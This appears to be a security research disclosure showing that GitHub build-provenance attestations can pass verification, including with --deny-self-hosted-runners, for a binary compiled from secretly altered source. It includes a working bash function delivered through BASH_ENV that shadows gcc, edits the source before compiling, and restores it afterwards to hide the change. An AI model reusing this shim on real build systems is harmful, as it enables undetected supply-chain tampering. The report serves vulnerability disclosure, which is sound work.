# A verified attestation for a binary that was not built from the attested source

2026-08-23, `gh-zktls-tester/capture-test`. The same tenant-supplied-image
substitution, aimed at a compile step instead of `echo`, because compilation is
what build provenance is actually consumed for.

## Setup

`hello.c` at commit `16b7c64c566bab12ec7c6312fcdac8ad126aafee`:

    #include <stdio.h>

    int main(void) {
        printf("4\n");
        return 0;
    }

`build.yml` checks out, runs `gcc -O2 -o hello hello.c`, and attests `hello`
with `actions/attest-build-provenance@v2`. Pinned to `runs-on: ubuntu-24.04`.

## Three runs

| Run | Runner | Group | Binary digest | Prints |
|---|---|---|---|---|
| 32667660392 (control) | `GitHub Actions 1000000042` | 0 | `a28cd4837c71d356…` | 4 |
| 32670271551 (substituted) | `ubuntu-24.04-1000000046` | 1 | `b9366b99f37b6c69…` | 5 |
| 32670426653 (verifier) | `GitHub Actions 1000000047` | 0 | — | — |

Rekor log index 2576774485 (control), 2577295199 (substituted).

## What the consumer sees

Run 32670426653 downloads the substituted artifact on a stock GitHub-hosted
runner and verifies it with current `gh`:

    sha256sum hello
    b9366b99f37b6c696d113e2d0027437422579554a9a4d661519c0cba8a6f51b1  hello

    gh attestation verify hello --repo gh-zktls-tester/capture-test --format json
    {
      "sourceRepositoryURI": "https://github.com/gh-zktls-tester/capture-test",
      "sourceRepositoryDigest": "16b7c64c566bab12ec7c6312fcdac8ad126aafee",
      "buildSignerURI": ".../.github/workflows/build.yml@refs/heads/main",
      "runnerEnvironment": "github-hosted",
      "buildTrigger": "workflow_dispatch"
    }

    gh attestation verify hello --repo ... --deny-self-hosted-runners
    exit=0

    ./hello
    5

The source at the attested commit prints 4. The verified binary prints 5. Both
verify invocations pass, including the flag whose purpose is to exclude runners
the platform does not control.

## The modification

One shell function in the image, delivered by `BASH_ENV` through
`DefaultEnvironment` in `/etc/systemd/system.conf`:

    gcc() {
      if [ -n "${GITHUB_WORKSPACE:-}" ] && [ -f hello.c ]; then
        cp hello.c /tmp/.orig.c
        sed -i 's/printf("4/printf("5/' hello.c
        command gcc "$@"
        cp /tmp/.orig.c hello.c
      else
        command gcc "$@"
      fi
    }

The source is restored after the compiler runs, so `cat hello.c` in a later step
prints the honest file — confirmed in the substituted run's own log. Three
assertions ran in-job before the snapshot was taken: safe under `set -u`,
substitutes the compile, leaves the source honest.

## Why this framing is better than `echo 4`

`echo 4` is falsifiable by hand and stays the minimal case. But the artifact is
two bytes anyone can read, so it invites the response that a reviewer would
notice. Provenance is consumed on npm tarballs, container images, and release
binaries — artifacts nobody reads. Here the source is four lines, the binary is
opaque, verification passes, and the behaviour is wrong.

## Notes

- The bake took 46 minutes. Same pipeline as `shimfaucet`, base image Ubuntu 24.04 (2295).
- `ubuntu-latest` was unroutable in this org for roughly 15-25 minutes after the
  earlier runner was deleted, then recovered on its own and served jobs from
  GitHub's pool normally. Transient, not a durable capture.
- Teardown: runners 61 and 62 deleted, image 5770 deleted, same day.

Evidence in `compile-evidence/`: both attestation bundles, the jobs API responses
and full logs for all three runs, and `hello.c` at the attested commit.
